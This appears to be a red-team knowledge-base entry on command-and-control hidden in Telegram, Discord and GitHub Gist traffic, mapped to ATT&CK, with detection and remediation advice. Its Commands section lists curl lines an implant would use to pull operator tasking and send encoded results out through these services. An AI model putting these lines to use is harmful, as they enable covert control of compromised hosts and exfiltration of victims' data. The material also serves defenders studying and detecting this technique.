---
id: COMM-C2-OVER-LEGITIMATE-WEB-SERVICES-TELEGRAM-DISCORD-GITHUB
title: "C2 over Legitimate Web Services (Telegram, Discord, GitHub)"
category: command-and-control
attack: ["T1102.002", "T1102.001", "T1071.001"]
platforms: ["windows", "linux", "macos", "web"]
tags: ["web-service", "telegram", "discord", "dead-drop", "trusted-sites"]
tools: ["curl", "telegram-bot-api", "discord-webhook", "github-gist-api"]
risk: low
---
# C2 over Legitimate Web Services (Telegram, Discord, GitHub)

> **ATT&CK:** T1102.002, T1102.001, T1071.001 · **Category:** Command & Control · **Platforms:** windows, linux, macos, web · **OPSEC risk:** low

## Overview

This technique hides C2 inside traffic to popular, trusted web services (Telegram's Bot API, Discord webhooks/bots, and GitHub Gists), so beacons blend with normal SaaS usage and ride valid TLS certificates to allowlisted domains. The operator posts tasking to the service (a Telegram chat, a Discord channel, or a private Gist) and the implant polls it for commands, returning results the same way (bidirectional communication). A read-only variant uses a Gist as a dead-drop resolver that only hands out the real C2 address or encoded tasking, so the implant never hardcodes operator infrastructure.

## Commands

```bash
# Telegram: implant long-polls getUpdates to pull operator commands from the control chat (bidirectional C2, T1102.002).
curl -s "https://api.telegram.org/bot<BOT_TOKEN>/getUpdates?offset=<OFFSET>"
# Telegram: post base64-encoded command output back to the operator's chat.
curl -s "https://api.telegram.org/bot<BOT_TOKEN>/sendMessage" --data-urlencode "chat_id=<CHAT_ID>" --data-urlencode "text=<B64_RESULT>"
# Discord: one-way beacon/exfil via an incoming webhook (needs no bot token), useful for result/exfil-only channels.
curl -s -H "Content-Type: application/json" -d '{"content":"<B64_RESULT>"}' "https://discord.com/api/webhooks/<WEBHOOK_ID>/<WEBHOOK_TOKEN>"
# GitHub: read a private Gist used as a dead-drop resolver holding current tasking or the real C2 address (T1102.001).
curl -s -H "Authorization: token <PAT>" https://api.github.com/gists/<GIST_ID>
# GitHub: patch the Gist to return base64-encoded output to the operator, completing a bidirectional dead-drop.
curl -s -X PATCH -H "Authorization: token <PAT>" https://api.github.com/gists/<GIST_ID> -d '{"files":{"<FILE>.txt":{"content":"<B64_RESULT>"}}}'
```

## Detection & OPSEC

because the destinations (api.telegram.org, discord.com / discordapp.com, api.github.com, gist.github.com) are reputable and TLS-protected, perimeter tools see only valid SaaS traffic, so signal is low. Detection shifts to process context and behavior: a non-browser, non-developer process (a script, a renamed binary, powershell.exe) making HTTPS calls to these APIs is anomalous and visible via Sysmon Event ID 3 / EDR network events tied to the initiating process. Proxy and DNS logs reveal hosts or server VLANs contacting chat/code-hosting domains with no business reason, and periodic low-variance polling (even to a trusted domain) surfaces in NetFlow beacon analysis. CASB/SWG category logs, GitHub audit logs (Gist reads/edits and PAT usage), and TLS SNI/JA3 analytics help attribute the activity. Noise level: low — this is 'living off trusted sites', so behavioral and host-side telemetry matter far more than network signatures.

## Remediation

Apply egress allowlisting and SaaS governance: block Telegram, Discord and raw GitHub/Gist API access from servers and segments with no legitimate need, and route the rest through a TLS-inspecting SWG/CASB with category control (chat, code-hosting). Alert when non-browser or non-developer processes contact these APIs (EDR plus Sysmon Event ID 3) and baseline which hosts legitimately use them. Enforce GitHub organization policy: restrict personal access tokens, monitor Gist creation/edits and token use in the audit log, and disable public Gists where possible. Feed beacon-detection analytics with proxy/NetFlow data to catch periodic polling even to trusted domains, and treat an unmanaged process talking to a chat API as suspicious.

## References

- https://attack.mitre.org/techniques/T1102/002/
- https://attack.mitre.org/techniques/T1102/001/
- https://attack.mitre.org/techniques/T1071/001/

